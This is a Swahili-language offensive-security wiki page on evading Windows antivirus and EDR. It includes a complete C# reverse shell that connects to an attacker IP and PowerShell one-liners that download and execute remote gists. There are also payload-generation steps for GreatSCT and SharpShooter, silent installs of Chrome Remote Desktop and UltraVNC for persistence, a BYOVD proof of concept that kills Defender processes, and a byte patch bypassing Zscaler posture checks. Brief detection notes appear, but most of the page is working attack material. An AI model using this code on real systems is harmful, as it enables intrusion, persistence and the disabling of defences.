Kwa kuwa payload itapakiwa moja kwa moja kwenye kumbukumbu bila kugusa diski, tutahitaji tu kuwa na wasiwasi kuhusu kurekebisha AMSI kwa mchakato mzima.

Mifumo mingi ya C2 (sliver, Covenant, metasploit, CobaltStrike, Havoc, n.k.) tayari ina uwezo wa kutekeleza mikusanyiko ya C# moja kwa moja kwenye kumbukumbu, lakini kuna njia tofauti za kufanya hivyo:

- **Fork\&Endesha**

Hii inahusisha **kuanzisha mchakato mpya wa kutumiwa kama kafara**, kuingiza msimbo wetu hasidi wa baada ya unyonyaji kwenye mchakato huo mpya, kutekeleza msimbo wetu hasidi na, ukikamilika, kuua mchakato huo mpya. Njia hii ina faida na hasara zake. Faida ya mbinu ya fork and run ni kwamba utekelezaji hufanyika **nje ya** mchakato wetu wa implant ya Beacon. Hii ina maana kwamba jambo likienda mrama au kugunduliwa katika hatua yetu ya baada ya unyonyaji, kuna **uwezekano mkubwa zaidi** wa **implant yetu kuendelea kuwepo.** Hasara ni kwamba kuna **uwezekano mkubwa zaidi** wa kugunduliwa na **ugunduzi wa kitabia**.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **Ndani ya mstari**

Hii ni kuhusu kuingiza msimbo hasidi wa baada ya unyonyaji **kwenye mchakato wake wenyewe**. Kwa njia hii, unaweza kuepuka kuunda mchakato mpya na kuufanyia uchunguzi na AV, lakini hasara ni kwamba utekelezaji wa payload yako ukienda mrama, kuna **uwezekano mkubwa zaidi** wa **kupoteza beacon yako** , kwa kuwa inaweza kuanguka.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Ukitaka kusoma zaidi kuhusu kupakia mikusanyiko ya C#, tafadhali angalia makala hii [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) na BOF yao ya InlineExecute-Assembly ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

Unaweza pia kupakia mikusanyiko ya C# **kutoka PowerShell**; angalia [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) na [video ya S3cur3th1sSh1t](https://www.youtube.com/watch?v=oe11Q-3Akuk).

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>Upakiaji upya wa zana za .NET kwa WebAssembly kwa kutumia NativeAOT (WasmForge)

Mbinu za kawaida za `execute-assembly` huhifadhi MSIL inayotambulika na hatimaye kuanzisha CLR. **WasmForge** badala yake hubadilisha msingi wa utekelezaji: huhamisha mradi wa C# hadi kwenye lengo la majaribio la NativeAOT-LLVM WASI, huukompile mapema kuwa WebAssembly na kupachika moduli hiyo ndani ya host ya Windows PE inayotumia Wazero. Mchakato unaotokana na hilo hauhitaji CLR, JIT, au host ya `dotnet` ya lengwa, kwa hivyo sheria zinazotegemea tu majina ya mikusanyiko inayodhibitiwa, upakiaji wa CLR, AMSI, au .NET ETW hupoteza mwonekano wa moja kwa moja. Hii ni mbinu ya kukwepa ugunduzi/kufungasha, si mbinu ya kukwepa mipaka ya ruhusa—programu ya ndani huendelea kutumia ruhusa za zana asili na kuwa na tabia ileile ya mfumo wa uendeshaji inayoweza kuonekana.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>Kuunda mradi wa C#

Njia inayopendekezwa ya kuunda mradi ni kutumia mazingira yake ya Docker, kwa kuwa yana SDK ya .NET 10, mzigo wa kazi wa NativeAOT-LLVM, WASI SDK 24.0, linker na vitegemezi vya kusaini. Faili ya `.csproj` hutambuliwa kiotomatiki; mchakato wa ujenzi wa hatua moja huhamisha mradi, kurekebisha uoanifu, kukompile WASM, kutengeneza PE na kusaini.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Kwa utatuzi wa matatizo au kukagua msimbo uliotengenezwa, gawanya mchakato katika `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm`, na hatua ya mwisho ya `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`. Picha ya ujenzi pia hutumia wrapper ya `wasm-component-ld` ili kuepuka usimbaji wa vipengele wa WASI Preview 2 na kutoa moduli ya kawaida inayotarajiwa na mazingira ya utekelezaji yaliyopachikwa.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>Kuunganisha C# ya wasm32 na Win32 ya x64

Huu si mkusanyo upya unaofanya kazi bila mabadiliko. NativeAOT-WASI haina baadhi ya vipengele vya BCL vinavyolenga Windows au hubadilisha utendaji wake, na programu ya ndani ya wasm32 kwa kawaida hutenga nafasi za viashiria za baiti nne huku API za x64 zikiweza kurudisha viashiria vya baiti nane. WasmForge hushughulikia matatizo haya mawili kwa kutumia tabaka zifuatazo zinazozalishwa:<sup>[[44]](#references)</sup>

1. Kirekebishaji cha chanzo hurekebisha tofauti za kisemantiki mahususi kwa AOT na kuelekeza upya miito isiyoungwa mkono ya registry, pipes, WMI, utambulisho, huduma za saraka, matoleo ya faili, LSA na mingineyo kwa visaidizi vya `Wf*`.
2. Kichanganuzi cha P/Invoke hutoa ramani za NativeAOT `DirectPInvoke` ili miito ya `[DllImport]` iunganishwe na alama za C bridge zilizounganishwa badala ya kupakia DLL iliyotangazwa kwa nguvu ndani ya guest.
3. Viashiria vinavyoelekezwa kwa host hutumia `ulong` katika C# na `uint64_t` katika C. Kisambazaji cha jumla hupeleka mwito kwa kidhibiti cha Win32 cha host; `out8_mask` huashiria nafasi halisi za matokeo za baiti nane ambazo sehemu zake za juu lazima zihifadhiwe. Matokeo yenye umbo la wasm32 ambayo hayajawekewa alama hutumia ulinzi wa snapshot/restore ili uandishi wa x64 usiharibu baiti nne zilizo karibu.
4. Bridges maalum za host hushughulikia shughuli zisizoweza kutoshea katika usambazaji wa jumla wa syscall, kama vile ufikiaji wa akiba ya tiketi za LSA, shughuli za Kerberos/BCrypt zenye matokeo yenye muundo, trafiki ya TCP KDC na hoja za LDAP.

Kwa mfano, kifungashio cha `version.dll!VerQueryValueW` hupitisha anwani nne za host na kuweka biti 2 na 3 (`0xC`) kwa sababu kielekezi cha thamani na urefu ni nafasi za matokeo za baiti nane. Kifungashio chenyewe hubaki cha jumla na hukabidhi jina la DLL, jina la export, hoja na mask kwa `wf_call_v2`; host hutafsiri viashiria na kuita API asilia.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Vikwazo na viashiria vya ugunduzi

Msimbo unaotegemea sana reflection, upakiaji wa assembly kwa nguvu, callbacks za native holela, na miundo changamano ya x64 inayorejeshwa kwenye kumbukumbu ya WASM bado inaweza kuhitaji marekebisho mahususi kwa kila zana au kushindwa kabisa. Soketi za jumla za WASI Preview 2 pia zinaweza kufikia stubs zisizofanya chochote, kwa hiyo zana zinazoungwa mkono hutumia shims za host mahususi kwa itifaki. Thibitisha kila amri dhidi ya build asilia badala ya kudhani kuwa vipengele vina ulinganifu.<sup>[[44]](#references)[[45]](#references)</sup>

Mbinu hii huhamisha telemetry badala ya kufanya payload isionekane. Ugunduzi unaweza kuelekezwa kwenye PE iliyo na moduli ya WASM au inayoitengeneza, tabia ya runtime inayofanana na Wazero, ugawaji na unakili usio wa kawaida wa kumbukumbu kati ya host na guest, usambazaji wa jumla wa Win32 wa moja kwa moja, hitilafu za sahihi na rasilimali za PE, pamoja na miito ya API na trafiki ya mtandao inayotokana na hayo. Kwa hiyo, kutokuwepo kwa matukio ya upakiaji wa CLR, AMSI au .NET ETW hakupaswi kuchukuliwa kama ushahidi kwamba mchakato hauna madhara.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>Kutumia Lugha Nyingine za Upangaji

Kama ilivyopendekezwa katika [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins), inawezekana kutekeleza msimbo hasidi kwa kutumia lugha nyingine kwa kuipa mashine iliyoathiriwa ufikiaji **wa mazingira ya mkalimani yaliyosakinishwa kwenye SMB share inayodhibitiwa na Mshambuliaji**.

Kwa kuruhusu ufikiaji wa Binaries za Mkalimani na mazingira kwenye SMB share, unaweza **kutekeleza msimbo wowote ndani ya kumbukumbu** ya mashine iliyoathiriwa kwa kutumia lugha hizi.

Repo inaeleza: Defender bado huchanganua hati, lakini kwa kutumia Go, Java, PHP na kadhalika tuna **unyumbufu zaidi wa kukwepa sahihi tuli**. Majaribio kwa hati za reverse shell zisizofichwa kwa njia ya obfuscation katika lugha hizi yamefanikiwa.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>Kuhifadhi upya WebAssembly ili kukwepa uchanganuzi tuli

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## <span class="translation-source-anchor" id="tokenstomping"></span>Kukanyaga Tokeni

Kukanyaga tokeni hubadilisha tokeni ya ufikiaji ya bidhaa ya usalama kama vile EDR au AV. Kupunguza ruhusa za tokeni kunaweza kuacha mchakato ukiendelea huku kukizuia kufanya ukaguzi au hatua za kurekebisha zinazohitaji ruhusa za juu.

Ili kuzuia hili, Windows inaweza **kuzuia michakato ya nje** kupata vishikizo vya tokeni za michakato ya usalama.

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>Kutumia Programu Zinazoaminika

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Eneo-kazi la Mbali la Chrome

Kama ilivyoelezwa katika [**chapisho hili la blogu**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide), ni rahisi tu kusakinisha Chrome Remote Desktop kwenye Kompyuta ya mwathiriwa, kisha kuitumia kuiteka na kudumisha ufikiaji:<sup>[[35]](#references)</sup>
1. Pakua kutoka https://remotedesktop.google.com/, bofya "Set up via SSH", kisha ubofye faili ya MSI ya Windows ili kuipakua.
2. Endesha kisakinishi kimyakimya kwenye kompyuta ya mwathiriwa (ruhusa za msimamizi zinahitajika): `msiexec /i chromeremotedesktophost.msi /qn`
3. Rudi kwenye ukurasa wa Chrome Remote Desktop na ubofye Inayofuata. Kisha kichawi kitakuomba uidhinishe; bofya kitufe cha Authorize ili kuendelea.
4. Tekeleza amri iliyotolewa baada ya kufanya marekebisho yanayohitajika: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (kigezo cha `--pin` huweka PIN bila kutumia kiolesura cha picha).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>Mbinu za Kina za Kukwepa Utambuzi

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

Kukwepa utambuzi ni mada ngumu sana; wakati mwingine inabidi uzingatie vyanzo vingi tofauti vya telemetry katika mfumo mmoja tu, kwa hiyo karibu haiwezekani kubaki bila kugunduliwa kabisa katika mazingira yaliyokomaa.

Kila mazingira unayokabiliana nayo yatakuwa na uwezo na udhaifu wake.

Ninakuhimiza sana uangalie mazungumzo haya kutoka kwa [@ATTL4S](https://twitter.com/DaniLJ94), ili upate utangulizi wa mbinu za kina zaidi za kukwepa utambuzi.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

Haya pia ni mazungumzo mengine mazuri kutoka kwa [@mariuszbit](https://twitter.com/mariuszbit) kuhusu Kukwepa Utambuzi kwa Kina.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**Mbinu za Zamani**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Angalia ni sehemu zipi Defender inaziona kuwa hasidi**

Unaweza kutumia [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck), ambayo **itaondoa sehemu za faili ya binary** hadi **itambue ni sehemu gani Defender** inayoiona kuwa hasidi na kukuonyesha sehemu hiyo.\
Zana nyingine inayofanya **jambo hilohilo ni** [**avred**](https://github.com/dobin/avred) yenye huduma inayopatikana kwenye wavuti kupitia [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### <span class="translation-source-anchor" id="telnet-server"></span>**Seva ya Telnet**

Hadi Windows 10, Windows zote zilikuja na **seva ya Telnet** ambayo ungeweza kusakinisha (kama msimamizi) kwa kufanya:

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

Ifanye **ianze** mfumo unapowashwa na **iiendeshe** sasa:

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Badilisha mlango wa telnet** (kwa kujificha) na uzime ngome ya mtandao:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

Ipakue kutoka: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (unahitaji vipakuliwa vya bin, si kisakinishi)

**KWENYE KOMPYUTA MWENYEJI**: Tekeleza _**winvnc.exe**_ na usanidi seva:

- Washa chaguo la _Disable TrayIcon_
- Weka nenosiri katika _VNC Password_
- Weka nenosiri katika _Nenosiri la Kutazama Pekee_

Kisha, hamisha faili ya binary _**winvnc.exe**_ na faili **iliyoundwa hivi karibuni** ya _**UltraVNC.ini**_ ndani ya **mwathiriwa**

#### <span class="translation-source-anchor" id="reverse-connection"></span>**Muunganisho wa kurudi**

**Mshambuliaji** anapaswa **kutekeleza ndani ya** **mwenyeji** wake faili ya binary `vncviewer.exe -listen 5900` ili iwe **tayari** kupokea **muunganisho wa VNC** wa kurudi. Kisha, ndani ya **mwathiriwa**: Anzisha daemon ya winvnc `winvnc.exe -run` na uendeshe `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**ONYO:** Ili kudumisha usiri, kuna mambo machache ambayo hupaswi kufanya

- Usianzishe `winvnc` ikiwa tayari inafanya kazi, la sivyo utasababisha [dirisha ibukizi](https://i.imgur.com/1SROTTl.png). Angalia ikiwa inafanya kazi kwa kutumia `tasklist | findstr winvnc`
- Usianzishe `winvnc` bila `UltraVNC.ini` katika saraka hiyo hiyo, la sivyo itasababisha [dirisha la usanidi](https://i.imgur.com/rfMQWcf.png) kufunguka
- Usiendeshe `winvnc -h` kwa ajili ya msaada, la sivyo utasababisha [dirisha ibukizi](https://i.imgur.com/oc18wcu.png)

### GreatSCT

Ipakue kutoka: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

Ndani ya GreatSCT:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

Sasa **anzisha msikilizaji** kwa kutumia `msfconsole -r file.rc` na **utekeleze** **mzigo wa xml** kwa kutumia:

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**Defender ya sasa itasitisha mchakato haraka sana.**

Kwa kazi za MSBuild zinazopakiwa kutoka kwenye DLL ya .NET iliyokusanywa mapema badala ya kukusanywa moja kwa moja, angalia [Kazi za MSBuild za .NET zilizokusanywa mapema](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks).

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>Kukusanya reverse shell yetu wenyewe

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>Reverse shell ya kwanza ya C#

Iunde kwa kutumia:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

Itumie kwa:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>Kutumia compiler ya C#

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

Upakuaji na utekelezaji wa kiotomatiki:

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

Orodha ya vifichaji vya C#: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Kutumia Python kwa mfano wa vifaa vya kuingiza wakati wa ujenzi:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>Zana nyingine

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>Zaidi

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>Leta Kiendeshi Chako Hatarishi (BYOVD) – Kuzima AV/EDR kutoka Nafasi ya Kernel

Storm-2603 ilitumia kifaa kidogo cha matumizi ya koni kinachojulikana kama **Antivirus Terminator** kuzima ulinzi wa vituo vya mwisho kabla ya kusambaza programu ya ukombozi. Zana hii huja na **kiendeshi chake chenye hitilafu lakini kilichosainiwa** na kukitumia vibaya kutoa amri za kernel zenye upendeleo ambazo hata huduma za AV za Protected-Process-Light (PPL) haziwezi kuzuia.<sup>[[12]](#references)</sup>

Mambo muhimu ya kuzingatia
1. **Kiendeshi kilichosainiwa**: Faili inayowasilishwa kwenye diski ni `ServiceMouse.sys`, lakini jozi ya programu ni kiendeshi kilichosainiwa kihalali `AToolsKrnl64.sys` kutoka “System In-Depth Analysis Toolkit” ya Antiy Labs. Kwa kuwa kiendeshi hicho kina sahihi halali ya Microsoft, hupakiwa hata wakati Driver-Signature-Enforcement (DSE) imewezeshwa.
2. **Usakinishaji wa huduma**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   Mstari wa kwanza husajili kiendeshi kama **huduma ya kernel** na wa pili hukianzisha ili `\\.\ServiceMouse` ipatikane kutoka kwa nafasi ya mtumiaji.
3. **IOCTL zinazotolewa na kiendeshi**
   | Msimbo wa IOCTL | Uwezo                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | Kusitisha mchakato wowote kwa kutumia PID (hutumika kusimamisha huduma za Defender/EDR) |
   | `0x990000D0` | Kufuta faili yoyote kutoka kwenye diski |
   | `0x990001D0` | Kushusha kiendeshi na kuondoa huduma |

   Mfano mdogo wa uthibitisho wa dhana katika C:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **Kwa nini inafanya kazi**: BYOVD huruka kabisa ulinzi wa hali ya mtumiaji; msimbo unaotekelezwa kwenye kernel unaweza kufungua michakato *iliyolindwa* , kuisitisha, au kuchezea vipengee vya kernel bila kujali PPL/PP, ELAM au vipengele vingine vya uimarishaji.

Ugunduzi / Kupunguza hatari
•  Washa orodha ya Microsoft ya kuzuia viendeshi hatarishi (`HVCI`, `Smart App Control`) ili Windows ikatae kupakia `AToolsKrnl64.sys`.
•  Fuatilia uundaji wa huduma mpya za *kernel* na utoe tahadhari kiendeshi kinapopakiwa kutoka kwenye saraka inayoweza kuandikiwa na kila mtu au kisipokuwapo kwenye orodha ya viendeshi vinavyoruhusiwa.
•  Fuatilia vipini vya hali ya mtumiaji kwa vipengee maalum vya kifaa vinavyofuatwa na miito ya kutiliwa shaka ya `DeviceIoControl`.

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>Kukwepa Ukaguzi wa Mkao wa Zscaler Client Connector kwa Kurekebisha Jozi ya Programu kwenye Diski

**Client Connector** ya Zscaler hutekeleza kanuni za mkao wa kifaa kwenye kifaa chenyewe na kutegemea Windows RPC kuwasilisha matokeo kwa vipengee vingine. Chaguo mbili dhaifu za usanifu huwezesha ukwepaji kamili:

1. Tathmini ya mkao wa usalama hufanyika **kwenye kifaa cha mteja pekee** (boolean hutumwa kwa seva).
2. Miisho ya ndani ya RPC huthibitisha tu kwamba faili ya programu inayounganishwa **imetiwa saini na Zscaler** (kupitia `WinVerifyTrust`).<sup>[[11]](#references)</sup>

Kwa **kubandika viraka kwenye faili nne za programu zilizotiwa saini kwenye diski** , mbinu zote mbili zinaweza kuzimwa:

| Programu ya jozi | Mantiki ya awali imewekewa kiraka | Matokeo |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | Hurejesha `1` kila wakati, kwa hivyo kila ukaguzi huonyesha kuwa vigezo vimetimizwa |
| `ZSAService.exe` | Mwito usio wa moja kwa moja kwa `WinVerifyTrust` | Imebadilishwa kuwa NOP ⇒ mchakato wowote (hata ambao haujasainiwa) unaweza kuunganishwa kwenye mabomba ya RPC |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | Imebadilishwa na `mov eax,1 ; ret` |
| `ZSATunnel.exe` | Ukaguzi wa uadilifu kwenye handaki | Umepitishwa kwa mkato |

Dondoo la kiraka kidogo:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

Baada ya kubadilisha faili asili na kuwasha upya msururu wa huduma:

* **Ukaguzi wote** wa mkao wa usalama huonyesha **kijani/vigezo vimetimizwa**.
* Faili za programu ambazo hazijasainiwa au zimebadilishwa zinaweza kufungua miisho ya RPC ya bomba lenye jina (kwa mfano, `\\RPC Control\\ZSATrayManager_talk_to_me`).
* Mwenyeji aliyeathiriwa hupata ufikiaji usio na vizuizi kwenye mtandao wa ndani uliofafanuliwa na sera za Zscaler.

Uchunguzi huu wa kisa unaonyesha jinsi maamuzi ya uaminifu yanayofanywa upande wa mteja pekee na ukaguzi rahisi wa sahihi vinavyoweza kushindwa kwa kubandika viraka kwenye baiti chache.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Matumizi mabaya ya utendakazi unaoaminika wa Microsoft Defender `BTR.sys`

